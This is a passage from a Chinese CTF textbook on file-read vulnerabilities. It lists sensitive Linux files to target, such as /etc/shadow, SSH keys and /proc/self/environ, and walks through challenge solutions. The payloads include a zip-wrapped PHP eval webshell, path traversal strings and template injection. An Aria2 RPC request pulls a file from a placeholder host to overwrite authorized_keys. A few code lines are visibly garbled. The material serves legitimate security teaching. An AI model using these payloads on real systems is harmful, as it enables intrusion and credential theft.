`/etc/shadow` 是 Linux 系统文件，存储用户信息和（可能的）密码（哈希）。只有 root 用户/组可以写入此文件，除了 root/shadow 用户外，没有用户可以读取它，因此在 CTF 比赛中通常不可读。

###### (4) /etc/apache2/*

`/etc/apache2/*` 是 Apache 配置文件，允许你获取有关 Web 目录、服务端口等信息。一些 CTF 挑战要求你泄露 Web 路径。

###### (5) /etc/nginx/*

`/etc/nginx/*` 是 Nginx 配置文件（适用于 Ubuntu 等系统），允许你获取有关 Web 目录、服务端口等信息。

###### (6) /etc/apparmor(.d)/*

`/etc/apparmor(.d)/*` 是 Apparmor 配置文件，可用于获取每个应用程序的系统调用允许列表或阻止列表。例如，你可以读取配置文件以查看 MySQL 是否禁用了系统调用，从而确定是否可以使用 UDF（用户定义函数）执行系统命令。

###### (7) /etc/(cron.d/*|crontab)

`/etc/(cron.d/*|crontab)` 是 cron 文件。一些 CTF 挑战会设置 cron 服务，读取这些配置文件将揭示隐藏目录或其他文件。

###### (8) /etc/environment

`/etc/environment` 是环境变量配置文件之一。环境变量可能泄露许多目录信息，甚至可能泄露密钥。

###### (9) /etc/hostname

`/etc/hostname` 代表主机名。

###### (10) /etc/hosts





`/etc/hosts` 是一个静态的主机名查找表，包含给定域名的 IP 地址对信息。通过这个文件，CTF 选手可以获取网络信息和内网 IP/域名。

1.  (11)

    `/etc/issue`

`/etc/issue` 指定了系统版本。

1.  (12)

    `/etc/mysql/*`

`/etc/mysql/*` 是 MySQL 的配置文件。

1.  (13)

    `/etc/php/*`

`/etc/php/*` 是 PHP 的配置文件。

1.  (14)

    `/proc` 目录

`/proc` 目录通常存储进程动态运行的各种信息，本质上是一个虚拟目录。注意：如果查看非当前进程的信息，那么 PID 可以被暴力枚举。如果想查看当前进程，只需将 `/proc/[pid]/` 替换为 `/proc/self/`。对应目录中的 `cmdline` 文件可以读取更敏感的信息，例如，使用 `mysql -uxxx -pxxxx` 登录 MySQL 时，`cmdline` 文件中会显示明文密码。
`/proc/[pid]/cmdline`（指向进程对应的终端命令）
有时，我们无法获取当前应用的目录，无法直接使用 `cwd` 命令跳转到当前目录。
`/proc/[pid]/cwd/`（指向进程的运行目录）
环境变量中可能存在 `secret_key`，也可以从 `environ` 中读取。
`/proc/[pid]/environ`（指向进程运行时的环境变量）

1.  (15)

    其他目录

可能存在其他 Nginx 配置文件的路径。
`/usr/local/nginx/conf/*`（源码安装或某些其他系统）
日志文件。
`/var/log/*`（通常有 Apache 2 的 Web 应用可以读取 `/var/log/apache2/access.log`）（从而分析日志并窃取其他选手的解题步骤）。
Apache 默认 Web 根目录。
`/var/www/html/`
PHP 会话目录。
`/var/lib/php(5)/sessions/`（用户会话泄露）
用户目录。
`[user_dir_you_know]/.bash_history`（历史命令泄露）
`[user_dir_you_know]/.bashrc`（部分环境变量）
`[user_dir_you_know]/.ssh/id_rsa(.pub)`（ssh 登录私钥/公钥）
`[user_dir_you_know]/.viminfo`（vim 使用记录）
有时我们想读取当前应用的可执行文件进行分析，但实际上可能存在一些安全措施阻止我们读取可执行文件，这种情况下我们可以尝试读取 `/proc/self/exe`。
`/proc/[pid]/fd/(1|2...)`（读取标准输出或标准错误或 `[pid]` 指向的进程的任何内容）
`/proc/[pid]/maps`（`[pid]` 进程的内存映射）
`/proc/[pid]/(mounts|mountinfo)` CTF 中常见于 Docker 环境。（在这种情况下，挂载点会暴露一些敏感路径）。
`/proc/[pid]/net/*`（`[pid]` 指向进程的网络信息，例如读取 `TCP` 将获取进程绑定的 TCP 端口）（`ARP` 会泄露同一网段的内网 IP 信息）

#### 1.3.2.2 Windows

Windows Web 应用任意文件读取漏洞在 CTF 挑战中并不常见，但当 Windows 与 PHP 结合使用时存在一个问题：可以使用“<”等符号作为通配符，在不知道完整文件名的情况下读取文件。详细内容在以下示例中描述。

### 1.3.3 文件读取漏洞示例

基于大量相关的 CTF 真实挑战，本节介绍文件读取漏洞的真实案例。

#### 1.3.3.1 士兵很狡猾（HCTF 2016）

【简介】传递给 `include` 函数的路径参数的前半部分可由攻击者控制，后半部分内容是确定的，不可控的部分是 `.php` 后缀。
```php
$fp = empty($_GET['fp']) ? 'fail' : $_GET['fp'];
if(preg_match('/\. \cr. /', $fp)){
    die('No No No!');
}
if(preg_match('/rm/i', $_SERVER["QUERY_STRING"]){
    die();
}
...
if($fp ! == 'fail'){
    if(! (include($fp.'.php'))){
```
`upload.php` 中有一个文件上传功能，但上传到服务器的文件名不受控制。
```php
// function.php
function create_imagekey(){
    return sha1($_SERVER['REMOTE_ADDR']. $_SERVER['HTTP_USER_AGENT'].time().mt_rand());
}
...
//upload.php
$imagekey = create_imagekey();
move_uploaded_file($name, "uploads/$imagekey.png");
echo "<script>location.href='?fp=show&imagekey=$imagekey'</script>";
...
```

【难度】 中等。

【知识点】 `php://` 协议的过滤器利用；通过 `zip://` 协议进行文件包含。

【解题思路】 启动挑战，发现首页只有一个上传表单，首先上传一个普通文件进行测试。通过劫持本地网络数据包，我们发现 POST 数据被传输到 `/?fp=upload`，然后跟踪数据包流，会发现结果跳转到 `/?fp=show&imagekey=xxx`。

从这里开始，不同经验水平的选手的思考方向会有所不同。

1.  (1)

    第一步

新手选手：继续测试文件上传功能。
有经验的选手：看到 `fp` 参数，会联想到文件指针，即 `fp` 的值可能与某个文件有关。

1.  (2)

    第二步

新手选手：我该如何绕过文件上传保护机制？

有经验的选手：直接访问 `show.php`、`upload.php`，或者尝试寻找名为 `show` 或 `upload` 具有特殊含义的 PHP 文件，或者将 `show`/`upload` 改为另一个已知的名为“home”的文件。

更有经验的选手：将 `fp` 参数的内容改为 `./show`、`../html/show` 等。我们无法知道它包含的目标文件的确切路径，如果是一个奇怪的路径，我们可能找不到原始的 PHP 文件，因此 `./show` 格式是解决这个问题的好方法，可以轻松判断是否存在任意文件包含漏洞。

1.  (3)

    第三步

新手选手：这个挑战一定需要 0day 来绕过保护。我应该放弃。
有经验的选手：根据直接访问 `show.php`/`upload.php` 和 `?fp=home` 的结果，判断存在文件包含漏洞。使用过滤器机制构造类似 `php://filter/convert.base64-encode/resource=xxx` 的攻击数据。读取文件并获取各种文件的源代码；使用 `zip://` 协议与上传的 Zip 文件，包含一个压缩的 Webshell 文件；然后通过 `zip://` 协议调用压缩包中的 Webshell，访问此 Webshell 的链接是 `?fp=zip://uploads/fe5e1c43e6e6bcfd506f0307e8ed6ec7ecc3821d.png%231&shell=phpinfo();`
`fe5e1c43e6e6bcfd506f0307e8ed6ec7ecc3821d.png`（zip 文件）
`1.php`（php 文件）=> `<?php eval($_GET['shell']);?>`

*   【总结】 ① 该挑战首先考察选手通过黑盒测试发现任意文件读取/包含相关漏洞的能力。每个人都有自己独特的测试方法。以上思路仅供参考。进行黑盒测试时，必须抓住参数中的关键词，并具备一定的联想能力。

*   ② 考察选手对过滤器的使用，例如 `php://filter/convert.Base64-encode`（通过 Base64 编码文件流）。

*   ③ 考察选手对 `zip://` 协议的使用：将文件流视为 Zip 文件流，并使用“#”（`%23`）选择压缩包中指定文件的文件流。

你可能不理解第③点，但这里解释一下。当我们上传一个 Zip 文件到服务器时，当使用 `zip://` 协议解析 zip 文件时，Zip 文件会根据其文件结构自动解析，然后通过“#（对应 URL 编码 `%23`）+文件名”索引 Zip 文件。（在上面的例子中，内部存储了一个名为 `1.php` 的文件。在这种情况下，整个文件流被定位到 `1.php`，因此包含的内容就是 `1.php` 的内容，如图 1.65 所示。
![](img/506531_1_En_1_Fig65_HTML.png)

图 1.65

执行过程

#### 1.3.3.2 PWNHUB-课堂




【简介】 使用 Django 框架进行开发，并以不安全的方式配置静态资源目录。

##### urls.py
```python
from django.conf.urls import url
from . import views

urlpatterns = [
    url('^$', views.IndexView.as_view(), name='index'),
    url('^login/$', views.LoginView.as_view(), name='login'),
    url('^logout/$', views.LogoutView.as_view(), name='logout'),
    url('^static/(?P<path>.*)', views.StaticFilesView.as_view(), name='static')
]
```

##### views.py
```python
class StaticFilesView(generic.View):
    content_type = 'text/plain'
    def get(self, request, *args, **kwargs):
        filename = self.kwargs['path']
        filename = os.path.join(settings.BASE_DIR, 'students', 'static', filename)
        name, ext = os.path.splitext(filename)
        if ext in ('.py', '.conf', '.sqlite3', '.yml'):
            raise exceptions.PermissionDenied('Permission deny')
        try:
            return HttpResponse(FileWrapper(open(filename, 'rb'), 8192),
                                content_type=self.content_type)
        except BaseException as e:
            raise Http404('Static file not found')
```

【难度】 中等。

【知识点】 Python (Django) 因静态资源配置错误导致的文件读取漏洞；Pyc 字节码文件反编译；Django 框架 ORM 注入。

【解题思路】 第一个漏洞：代码首先匹配用户传入的 URL 路径 `static/` 后的内容，然后将此内容传递给 `os.path.join`，与一些系统默认目录拼接后形成绝对路径，接着进行后缀名检查，检查通过后，绝对路径将被传入 `open()` 函数，读取文件内容并返回给用户。

第二个漏洞位于 `views.py` 的 `LoginView` 类中。可以看到，在加载用户传递的 JSON 数据后，加载的数据被直接传递给 `x.objects.filter`（一个 Django 原生的 ORM 函数）。

```python
class LoginView(JsonResponseMixin, generic.TemplateView):
    template_name = 'login.html'
    def post(self, request, *args, **kwargs):
        data = json.loads(request.body.decode())
        stu = models.Student.objects.filter(**data).first()
        if not stu or stu.passkey != data['passkey']:
            return self._jsondata('', 403)
        else:
            request.session['is_login'] = True
            return self._jsondata('', 200)
```

首先打开挑战链接，可以在 HTTP 响应头中看到服务器信息。
`Server: gunicorn/19.6.0 Django/1.10.3 CPython/3.5.2`
由此可知该挑战使用 Python 的 Django 框架开发。当遇到 Python 挑战未提供源码的情况时，我们可以首先尝试是否存在与目录遍历相关的漏洞（可能是 Nginx 不安全配置或 Python 框架不安全配置），这里使用 `"/etc/passwd"` 作为文件读取的测试，请求路径为：
`/static/../../../../../../etc/passwd`
可以发现确实存在任意文件读取漏洞，但当尝试读取 Python 源代码文件时，发现服务器过滤了几个常见的文件扩展名，包括 Python 扩展名、配置文件扩展名、Sqlite 文件扩展名和 YML 文件扩展名：
```python
if ext in ('.py', '.conf', '.sqlite3', '.yml'):
    raise exceptions.PermissionDenied('Permission deny')
```
是否有其他方法获取源代码？当在 Python 3 中运行一个 Python 文件时，运行模块会被缓存并存储在 `__pycache__` 目录中，其中的 pyc 字节码文件命名如下。
`[module_name]+".cpython-3"+\d + ".pyc"`
`__pycache__/views.cpython-34.pyc` 就是一个文件名示例。因此，我们可以获取这些缓存文件来得到源代码。

将利用路径替换如下。
`/static/.. /__pycache__/urls.cpython-35.pyc`
现在我们成功读取了 PYC 字节码文件。读取所有剩余的 PYC 文件，然后反编译 PYC 字节码文件以获取源代码。通过审查获得的源代码，我们发现了一个 ORM 注入漏洞，可以利用它来获取 flag 内容。参见图 1.66。
![](img/506531_1_En_1_Fig66_HTML.png)

图 1.66

获取 flag

*   【总结】 ① CTF 选手需要通过 HTTP 头中的指纹信息来判断挑战的环境。当然，这里可能涉及一些经验和技巧，需要通过实践积累。

*   ② 应熟悉 CTF 挑战所使用的环境和 Web 应用框架。即使 CTF 选手最初不熟悉，也必须快速搭建并学习环境和框架的特性，或查阅手册。注意：快速搭建环境和学习特性是 CTF 选手解决 Web 挑战的基本能力。

*   ③ 能够通过黑盒测试发现目录遍历漏洞，然后利用此漏洞读取任意文件。

*   ④ 源代码审计，根据 ②，在了解框架特性后，通过 ORM 注入获取 flag。

#### 1.3.3.3 Show Me the Shell I (TCTF/0CTF 2018 Final)

【简介】 该挑战的漏洞很明显。`UpdateHead` 函数是更新头像的函数。用户传递的 URL 的协议可以是 File 协议，然后在 `Download` 函数中触发 URL 组件的任意文件读取漏洞。

```java
// UserController.class
@RequestMapping(value={"/headimg.do"},method={org.springframework.web.bind.annotation.RequestMethod.GET})
public void UpdateHead(@RequestParam("url") String url){
    String downloadPath = this.request.getSession().getServletContext().getRealPath("/")+"/headimg/";
    String headurl = "/headimg/" + HttpReq.Download(url, downloadPath);
    User user = (User)this.session.getAttribute("user");
    Integer uid = user.getId();
    this.userMapper.UpdateHeadurl(headurl, uid);
}

// HttpReq.class
public static String Download(String urlString, String path){
    String filename = "default.jpg";
    if (endWithImg(urlString)) {
        try{
            URL url = new URL(urlString);
            URLConnection urlConnection = url.openConnection();
            urlConnection.setReadTimeout(5000);
            int size = urlConnection.getContentLength();
            if (size < 10240){
                InputStream is = urlConnection.getInputStream();
```

【难度】 简单。

【知识点】 Java URL 组件的 File 协议。

【解题思路】 反编译 Java 类字节码文件（JD）；通过代码审计在源代码中发现漏洞。

【总结】 CTF 选手必须积累经验并理解 URL 组件的协议。比赛后的共享幻灯片如图 1.67 所示。
![](img/506531_1_En_1_Fig67_HTML.png)

图 1.67

技巧解析

#### 1.3.3.4 BabyIntranet I (SCTF 2018)

【简介】 该挑战使用 Rails 框架开发，存在一个 Ruby On Rails 远程代码执行漏洞 (CVE-2016-0752)，并且可以任意读取文件（漏洞的根本原因是文件包含漏洞）。
```ruby
def show
    render params[:template]
end
```
阅读源代码发现，该应用使用 Rails 的 `Cookie-Serialize` 模块，通过读取应用的密钥来构造恶意的反序列化数据，从而执行恶意代码。
```ruby
#config/initializers/cookies_serializer.rb
Rails.application.config.action_dispatch.cookies_serializer = :json
```

【难度】 中等。

【知识点】 Ruby On Rails 框架任意文件读取漏洞；Rails cookies 反序列化漏洞。

【解题思路】 对应用进行指纹检测，通过指纹信息发现该应用是通过 Rails 框架开发的。然后可以在 HTML 源代码中找到软链接 `/layouts/c3JjX21w`，对软链接后的部分进行 Base64 解码，发现内容是 `src_ip`。检查 Rails 相关漏洞，发现动态模板渲染漏洞 (CVE-2016-0752)，将 `../../../../../../etc/passwd` 编码为 Base64 并放入 layouts 中，然后成功返回 `/etc/passwd` 文件的内容。




尝试渲染日志文件（`../log/development.log`）以执行任意代码失败，发现没有权限渲染此文件，读取了所有可读的代码或配置文件，发现使用了 `cookies_serializer` 模块。尝试读取当前用户的环境变量，发现没有权限，因此尝试读取 `/proc/self/environ`。获取密钥后，使用 Metasploit 中相应的 Ruby 反序列化攻击模块来利用该漏洞。

*   【总结】 ① 通过 Ruby On Rails 远程代码执行漏洞（CVE-2016-0752）实现任意文件读取（作者修改了漏洞代码并使用 Base64 编码对路径进行了编码），如图 1.68 所示。

*   ② 服务器禁止了日志的读取权限，因此无法通过渲染日志直接执行任意代码。通过阅读源代码，我们可以发现应用程序中使用了 Rails 的 `Cookie-Serialize` 模块。整个模块的处理机制是将真实的 `session_data` 序列化，然后使用 AES-CBC 模式加密，再进行两次 Base64 编码。处理流程如图 1.69 所示。

这也得到了服务器返回的关键字 `Set-Cookie` 的证实，参见图 1.70。

![](img/506531_1_En_1_Fig68_HTML.png)

图 1.68

结果

![](img/506531_1_En_1_Fig69_HTML.png)

图 1.69

执行过程

![](img/506531_1_En_1_Fig70_HTML.png)

图 1.70

结果

我们可以通过任意文件读取漏洞获取保存在 `/proc/self/environ` 中的环境变量，找到用于 AES 加密的 `secret_key`，然后使用 `secret_key` 加密恶意序列化数据。这样，当服务器执行反序列化操作时，就会触发漏洞执行恶意代码，如图 1.71 所示。

![](img/506531_1_En_1_Fig71_HTML.png)

图 1.71

结果

### 1.3.3.5 SimpleVN (BCTF 2018)

【介绍】 该挑战的功能主要分为以下两点。

(1) 用户可以设置要渲染的模板，但此模板有一定的限制。只能使用“.”以及字母和数字。此外，渲染模板的功能 API 仅允许 `127.0.0.1`（本地）发起请求。

```javascript
const checkPUG = (upug) => {
    const fileterKeys = ['global', 'require']
    return /^[a-zA-z0-9\.]*$/g.test(upug) && !fileterKeys.some(t => upug.toLowerCase().includes(t))
}
console.log('Generator pug template')
const uid = req.session.user.uid
const body = `#{${upug}}`
console.log('body', body)
const upugPath = path.join('users', utils.md5(uid), `${uid}.pug`)
console.log('upugPath', upugPath)
try {
    fs.writeFileSync(path.resolve(config.VIEWS_PATH, upugPath), body)
} catch (err) {
    ...
}
```

(2) 在挑战中，一个 API 通过本地代理发送请求。用户输入 URL，后端将启动 Chrome 浏览器请求该 URL，并对请求的页面进行截图并反馈给用户。当然，用户提交的 URL 也有一定的限制，必须是本地配置的 HOST（`127.0.0.1`）。这里有一个问题。我们在 `File` 协议中传递的 URL 的 HOST 部分是空的，因此这个检查也可以被绕过。

```javascript
const checkURL = (shooturl) => {
    const myURL = new URL(shooturl)
    return config.SERVER_HOST.includes(myURL.host)
}
```

【难度】 中等。

【知识】 浏览器支持的协议以及 `view-source:` 的使用；Node 模板注入；HTTP 请求头：`Range`。

【解题思路】 通过审计源代码，我们发现了模板注入漏洞和服务器端浏览器请求规则，并找到了解题方向：获取 flag 的路径，并读取 flag 的内容。

```javascript
const FLAG_PATH = path.resolve(constant.ROOT_PATH, '********')
const FLAGFILENAME = process.env.FLAGFILENAME || '********'
```

通过模板注入 `process.env.FLAGFILENAME` 获取 flag 文件名，然后通过模板注入 `process.env.PWD` 获取整个 Node 应用程序所在的目录，并使用 `view-source:` 将解析为 HTML 标签的结果输出，如图 1.72 所示。

![](img/506531_1_En_1_Fig72_HTML.png)

图 1.72

结果

使用 `file://` + 绝对路径读取 `config.js` 中的 `FLAG_PATH`。参见图 1.73。

![](img/506531_1_En_1_Fig73_HTML.png)

图 1.73

源代码

读取 flag 的内容，并使用 HTTP 请求头中的 `Range` 关键字来控制输出的起始字节和结束字节。本挑战中 flag 文件的内容非常大，直接请求无法输出 flag 的真实部分，需要在中间进行截断，参见图 1.74。

![](img/506531_1_En_1_Fig74_HTML.png)

图 1.74

结果

*   【总结】 ① 挑战中的任意文件读取漏洞与 NodeJS 无关。本质上，它利用了浏览器支持的协议，这是一个相对较新的挑战。

*   ② 读取文件的原则是按需读取，而不是盲目读取。盲目读取文件内容会浪费时间。

*   ③ 同一个比赛中另一个与使用浏览器特性相关的挑战是 SEAFARING2，通过 SSRF 漏洞攻击 selenium 服务器，控制浏览器请求 `file:///` 来读取本地文件。感兴趣的读者可以搜索这个挑战。

### 1.3.3.6 Translate (Google CTF 2018)

【介绍】 根据挑战返回的 `{{userQuery}}`，我们可以快速想到该挑战是模板注入，可以使用数学表达式 `{{ 3*3 }}` 进行测试。

```json
{
    "in_lang_query_is_spelled": "In french, <b>{{userQuery}}</b> is spelled<b ng-bind=\"i18n.word(userQuery)\"></b>."
}
```

使用 `{{this.$parent.$parent.window.angular.module('demo')._invokeQueue[3][2][1]}}` 读取一些代码片段，发现使用了 `i18n.template` 来渲染模板，通过 `i18n.template('./flag.txt')` 读取 flag。

![](img/506531_1_En_1_Figa_HTML.png)

【难度】 中等。

【知识】 Node 模板注入；通过 `i18n.template` 读取 flag。

【解题思路】 首先，找到模板注入，使用模板注入收集信息，获得足够信息后，使用模板注入，调用文件读取函数读取 flag 文件。

【总结】 该挑战涉及 Node 模板注入知识，要求玩家理解模板的语法；将模板注入漏洞转化为文件读取漏洞。

### 1.3.3.7 Watching Animated Get the Flag (PWNHUB)

【介绍】 扫描子域名时，发现一个记录了挑战环境搭建过程的网站（`blog.loli.network`），发现 Nginx 配置文件如下：

```nginx
location /bangumi {
    alias /var/www/html/bangumi/;
}
location /admin {
    alias /var/www/html/yaaw/;
}
```

利用目录遍历后，在父目录中找到了 Aria2 配置文件，参见图 1.75。

![](img/506531_1_En_1_Fig75_HTML.png)

图 1.75

获取 Aria2 配置文件

还发现 Aria2 服务在挑战服务器的 `6800` 端口上开放。

```ini
enable-rpc=true
rpc-allow-origin-all=true
seed-time=0
disable-ipv6=true
rpc-listen-all=true
rpc-secret=FLAG{infactthisisnotthecorrectflag}
```

【难度】 中等。

【知识】 Nginx 配置错误导致目录遍历；Aria2 任意文件写入漏洞。




【挑战解题】首先，收集必要信息，包括目录、子域名等。在测试过程中发现了 Nginx 配置错误（根据之前信息收集步骤获得的 Nginx 配置文件，也可以直接通过黑盒测试发现目录遍历漏洞。执行黑盒测试的关键条件是了解 Nginx 的特性及其可能存在的漏洞。这也可以节省我们信息收集所需的时间，直接进入解题的第二步）。利用 Nginx 目录遍历获取 Aria2 配置文件，获取`rpc-secret`，并使用`rpc-secret`利用 Aria2 任意文件写入漏洞将 ssh 公钥写入服务器。

首先，发送以下 payload 以配置服务端`allowoverwrite`选项为`true`。
```json
{"jsonrpc":"2.0","method":"aria2.changeGlobalOption","id":1,"params":["token:FLAG{infactthisisnotthecorrectflag}",{"allowoverwrite":"true"}]}
```
然后调用 API 下载远程文件，覆盖任意本地文件（此处直接覆盖 SSH 公钥），并通过 SSH 登录获取 flag。
```json
{"jsonrpc":"2.0","method":"aria2.addUri","id":1,"params":["token:FLAG{infactthisisnotthecorrectflag}",["http://x.x.x.x/1.txt"],{"dir":"/home/bangumi/.ssh","out":"Authorized_keys".}]}
```

#### 1.3.3.8 2013 年 (PWNHUB)

*   【介绍】 (1) 发现存在`.DS_Store`文件。参见图 1.76。

*   (2) `.DS_Store`文件泄露了当前目录结构。通过分析`.DS_Store`文件，发现存在`upload`和`pwnhub`等目录。

*   (3) `pwnhub`目录在 Nginx 文件中被配置为禁止访问（在比赛早期阶段无法获取 Nginx 配置文件，只能通过 HTTP 状态码 403 判断）。配置内容如下。

```
location /pwnhub/ {deny all;}
```

*   (4) 在`pwnhub`同级存在一个隐藏目录，其下的`index.php`文件可以上传任何 TAR 压缩包，并调用 Python 脚本自动解压上传的压缩包，同时返回压缩包中后缀为`.cfg`的文件内容。

```php
<?php
// 设置编码为 UTF-8 以避免中文乱码。
header('Content-Type:text/html;charset=utf-8');
##### 未上传文件时退出
$file = $_FILES['upload'];
##### 文件名不可预测性
$salt = Base64_encode('8gss7sd09129ajcjai2283u821hcsass').mt_rand(80,65535);
$name = (md5(md5($file['name']. $salt). $salt).' .tar');
if (!isset($_FILES['upload']) or !is_uploaded_file($file['tmp_name'])) {
    exit;
}
##### 将文件移动到适当文件夹
if (move_uploaded_file($file['tmp_name'], "/tmp/pwnhub/$name")) {
    $cfgName = trim(shell_exec('python /usr/local/nginx/html/6c58c8751bca32b9943b34d0ff29bc16/untar.py /tmp/pwnhub/'. $name)); and $name));
    $cfgName = trim($cfgName);
    echo "<p>更新配置成功，内容如下</p>";
    // echo '<br/>';
    echo '<textarea cols="30" rows="15">';
    readfile("/tmp/pwnhub/$cfgName");
    echo '</textarea>';
}
else {
    echo("失败！");
}
?>
```

```python
#/usr/local/nginx/html/6c58c8751bca32b9943b34d0ff29bc16/untar.py
import tarfile
import sys
import uuid
import os

def untar(filename):
    os.chdir('/tmp/pwnhub/')
    t = tarfile.open(filename, 'r')
    for i in t.getnames():
        if '...' in i or '.cfg' ! = os.path.splitext(i)[1]:
            return 'error'
        else:
            try:
                t.extract(i, '/tmp/pwnhub/')
            except Exception, e:
                return e
    else:
        cfgName = str(uuid.uuid1()) + '.cfg'
        os.rename(i, cfgName)
        return cfgName

if __name__ == '__main__':
    filename = sys.argv[1]
    if not tarfile.is_tarfile(filename):
        exit('error')
    else:
        print untar(filename)
```

*   (5) 通过分析 Linux crontab 任务，发现存在一个 cron 任务。

```
30 * * * * root sh /home/jdoajdoiq/jdijiqjwi/jiqji12i3198uax192/cron_run.sh
```

*   (6) `cron_run.sh`执行一个发送邮件的 Python 脚本，其中泄露了邮箱账号和密码。

```python
#coding:utf-8
import smtplib
from email.mime.text import MIMEText

mail_user = 'ctf_dicha@21cn.com'
mail_pass = '634DRaC62ehWK6X'
mail_server = 'smtp.21cn.com'
mail_port = 465...
```

*   (7) 通过泄露的邮箱信息登录，并在邮件中继续找到泄露的 VPN 账号密码。参见图 1.77。

*   (8) 通过 VPN 登录内网，找到一个具有可读 flag 应用的 Nginx 容器，但访问该应用时只显示`Oh Hacked`，没有其他输出。在同一 IP 的其他端口上存在一个以 Apache 为容器的 Discuz! X 3.4 应用。

```php
...$flag = "xxxxxxxxx";
include 'safe.php';
if($_REQUEST['passwd']='jiajiajiajia') {
    echo $flag;
}
...
```

![](img/506531_1_En_1_Fig76_HTML.png)

图 1.76

获取`.DS_Store`

![](img/506531_1_En_1_Fig77_HTML.png)

图 1.77

邮件内容

【难度】 中等。

【知识点】 Nginx 存在未授权访问目录漏洞，导致文件读取漏洞；构造包含软链接文件的 zip 文件，上传 zip 文件并读取目标文件；Discuz!X 3.4 存在任意文件删除漏洞。

【挑战解题】 扫描目录发现`.DS_Store`（这是 macOS 下默认自动生成的文件，主要用于记录目录中文件的位置，因此会包含文件名等信息），并通过解析`.DS_Store`文件获取当前目录下的所有子目录和文件。

```python
from ds_store import DSStore

with DSStore.open("DS_Store", "r+") as f:
    for i in f:
        print i
```

发现`upload`目录名末尾有一个多余的空格，想到可以利用 Nginx 解析漏洞（CVE-2013-4547）绕过`pwnhub`目录的权限限制。思路是利用 Nginx 解析漏洞，使其无法匹配 Nginx 配置文件中的正则表达式`/pwnhub`，参见图 1.78。

![](img/506531_1_En_1_Fig78_HTML.png)

图 1.78

结果

在`/pwnhub`目录中，存在一个同级目录，其中包含 PHP 文件。请求该 PHP 文件，发现存在一个上传表单。参见图 1.79。

![](img/506531_1_En_1_Fig79_HTML.png)

图 1.79

上传表单

通过 PHP 文件上传 TAR 归档文件，发现应用会自动解压上传的归档（`tarfile.open`），因此可以先在本地使用`ln -s`命令构造软链接文件，将文件名修改为`xxx.cfg`，然后使用`tar`命令压缩。上传 TAR 包后，会输出软链接指向文件的内容（参见图 1.80）。

![](img/506531_1_En_1_Fig80_HTML.png)

图 1.80

结果

读取`/etc/crontab`发现 crontab 中启动了一个奇怪的 cron 任务。

```
30 * * * * root sh /home/jdoajdoiq/jdijiqjwi/jiqji12i3198uax192/cron_run.sh
```

读取 crontab 中调用的 sh 脚本，发现内部运行一个 Python 脚本；然后读取 Python 脚本获取泄露的邮箱账号和密码，登录邮箱获取泄露的 VPN 账号和密码（参见图 1.81）。

![](img/506531_1_En_1_Fig81_HTML.png)

图 1.81

vpn 登录

成功连接 VPN 后，扫描 VPN 内网，发现部署的 Discuz!X 3.4 应用和一个 flag 读取服务。利用 Discuz!X 3.4 的任意文件删除漏洞删除`safe.php`，参见图 1.82。

*   【总结】 ① 挑战解题过程较长，选手应思路清晰。

*   ② 除了 Nginx 配置不当导致的目录遍历，它还存在可能泄露信息的历史漏洞。



解决此问题的思路如图 1.83 所示。通过构造软链接来读取任意文件存在许多挑战，例如 34c3CTF 的`extract0r`，此处不作详细介绍。

![](img/506531_1_En_1_Fig82_HTML.png)

图 1.82

获取 flag

![](img/506531_1_En_1_Fig83_HTML.png)

图 1.83

解题报告

### 1.3.3.9 Comment (网鼎杯 2018 线上赛)

【简介】 题目以一个登录页面开始，如图 1.84 所示。在挑战网站上发现存在`.git`目录。通过`GitHack`工具可以恢复程序的源代码，并对恢复的源代码进行审计。发现存在二次注入，如图 1.85 所示。

![](img/506531_1_En_1_Fig84_HTML.png)

图 1.84

登录表单

![](img/506531_1_En_1_Fig85_HTML.png)

图 1.85

源代码

【难度】 中等。

【知识点】 未删除的`.git`目录导致的源码泄露；二次注入（MySQL）；通过注入漏洞（`load_file`）读取文件内容（`.bash_history`->`.DS_Store`->`flag`）

【解题过程】 使用`BurpSuite`的`Intruder`模块爆破密码后的 3 个字节，参数设置如图 1.86 所示。

![](img/506531_1_En_1_Fig86_HTML.png)

图 1.86

Burp 中的参数设置

通过 git 目录泄露恢复应用源代码，通过审计源代码发现 SQL 注入（二次注入），并利用注入漏洞，但发现数据库中没有 flag；尝试使用`load_file`读取`/etc/passwd`文件内容，成功。记录用户名`www`及其工作目录：`/home/www/`；读取`/home/www/.bash_history`发现服务器的历史命令：

```
cd /tmp/unzip html.zip
rm -f html.zip
cp -r html /var/www/
cd /var/www/html/
rm -f .DS_Store
service apache2 start
```

根据`.bash_history`文件内容的提示，读取`/tmp/.DS_Store`，找到并读取 flag 文件`flag_8946e1ff1ee3e40f.php`（注意此处`load_file`结果需要编码，例如使用 MySQL 的`hex`函数）。

【总结】 本题是一个典型的文件读取与利用链。利用 MySQL 注入后，必须通过`.bash_history`泄露更多目录信息，然后读取收集到的信息中的其他文件。

### 1.3.3.10 The Ark Project (CISCN 2017)

【简介】 本题的服务包含注册和登录功能。使用管理员账户登录后，可以上传 AVI 文件，并自动将上传的 AVI 文件转换为 MP4 文件。

【难度】 简单。

【知识点】 使用内联注释绕过 SQL 注入 WAF；利用`FFMPEG`漏洞读取任意文件。

【解题过程】 遇到具有登录和注册功能的 CTF Web 题目时，首先尝试 SQL 注入。通过黑盒测试发现注册阶段存在 INSERT 注入漏洞。深入利用时会发现存在 WAF，然后使用内联注释绕过 WAF（`/* !50001select*/`），如图 1.87 所示。

![](img/506531_1_En_1_Fig87_HTML.png)

图 1.87

绕过 WAF

继续通过注入漏洞获取数据，获得管理员账户、加密密码和加密密钥（`st_key`），并通过 AES 解密获得明文密码。

使用注入得到的用户名和密码登录管理员账户，在管理员页面发现视频格式转换功能。猜测本题内容是`FFMPEG`的任意文件读取漏洞。

使用已知的漏洞利用脚本生成恶意 AVI 文件并上传，下载转换后的视频并播放，发现可以成功读取文件内容（`/etc/passwd`），如图 1.88 所示。

![](img/506531_1_En_1_Fig88_HTML.png)

图 1.88

结果

根据`/etc/passwd`文件的内容，发现存在一个名为`s0m3b0dy`的用户，并猜测 flag 在其用户目录中，即`/home/s0m3b0dy/flag(.txt)`；继续通过`FFMPEG`文件读取漏洞读取 flag，发现成功获得 flag，如图 1.89 所示。

![](img/506531_1_En_1_Fig89_HTML.png)

图 1.89

获取 flag

【总结】 ① 本题使用了典型的绕过 SQL 注入 WAF 的方法（内联注释）。

② 本题紧跟热门安全议题，文件读取的结果以新颖有趣的方式呈现。`FFMPEG`任意文件读取漏洞的原理主要是 HLS（HTTP Live Streaming）协议支持 File 协议，从而能够将文件读入视频中。

另一个具有特色文件读取和展示效果的比赛是 2018 年南京邮电大学校赛，该赛题挑战使用 PHP 动态生成图片。文件读取漏洞读取到的文件内容在利用时可以附加到图片上。如图 1.90 所示。

